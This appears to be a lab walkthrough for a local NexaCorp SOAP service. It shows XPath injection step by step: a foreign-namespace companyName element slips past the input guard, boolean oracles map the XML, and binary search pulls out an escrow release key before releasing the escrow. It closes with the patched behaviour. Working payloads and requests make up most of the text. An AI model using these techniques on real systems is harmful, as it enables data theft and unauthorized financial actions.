# SOAP-07 · Account search: a namespace the guard does not check

**Goal:** release escrow instruction ESC-2026-014 with its per-reset release key.
**Engine:** JDK 21.0.13 JAXP, XPath 1.0. **API:** SOAP 1.1, `http://127.0.0.1:8780/soap/CustomerAccounts` (WSDL: `?wsdl`).

1. Get an API token (see SOAP-05) and search for an account:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

   ```http
   POST /soap/CustomerAccounts HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer TOKEN
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexacorp:accounts:2022#SearchAccounts"

   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body>
     <acc:SearchAccounts xmlns:acc="urn:nexacorp:accounts:2022">
       <acc:criteria><acc:companyName>Fennwick</acc:companyName></acc:criteria>
     </acc:SearchAccounts>
   </soap:Body></soap:Envelope>
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: text/xml; charset=utf-8' -H 'SOAPAction: "urn:nexacorp:accounts:2022#SearchAccounts"' --data-binary @search.xml http://127.0.0.1:8780/soap/CustomerAccounts
   ```

2. `Fennwick' and 'a'='a` still finds Fennwick Bakeries, `Fennwick' and 'a'='b` finds nothing: the name is inside
   `contains(name,'…')`. But `(`, `[`, `/` and `|` are refused, so no function or path can be used.
3. The guard checks the elements of the `urn:nexacorp:accounts:2022` namespace. The handler takes the first element
   whose local name is `companyName`, in any namespace:

   ```xml
   <acc:criteria><x:companyName xmlns:x="urn:example">Fennwick') and (count(/crm/finance/*)=2) and contains(name,'</x:companyName></acc:criteria>
   ```

   Fennwick Bakeries comes back: the condition is true, and the guard never saw it.
4. Map the document with this oracle: `name(/crm/finance/*[2])='escrow'`,
   `count(/crm/finance/escrow/instruction)=5`, and the attribute names of an instruction,
   `name(/crm/finance/escrow/instruction[1]/@*[N])` for N = 1, 2, 3: `id`, `release-key`, `status` (JAXP lists
   attributes in name order), then
   `string-length(/crm/finance/escrow/instruction[@id='ESC-2026-014']/@release-key)=8`.
5. Read the key one character at a time, with a binary search over `ABCDEFGHJKLMNPQRSTUVWXYZ23456789`:
   `string-length(substring-before('ABCDEFGHJKLMNPQRSTUVWXYZ23456789', substring(/crm/finance/escrow/instruction[@id='ESC-2026-014']/@release-key,N,1))) < K`
   (about 5 requests per character).
6. Release the instruction:

   ```xml
   <acc:ReleaseEscrow xmlns:acc="urn:nexacorp:accounts:2022">
     <acc:reference>ESC-2026-014</acc:reference><acc:releaseKey>XXXXXXXX</acc:releaseKey>
   </acc:ReleaseEscrow>
   ```

   with `SOAPAction: "urn:nexacorp:accounts:2022#ReleaseEscrow"`. The answer says `released`. The lab is solved.
7. The patched build reads only `acc:criteria/acc:companyName` and binds it as `$name`: the foreign element is
   ignored, and the request fails with "criteria/companyName is required".
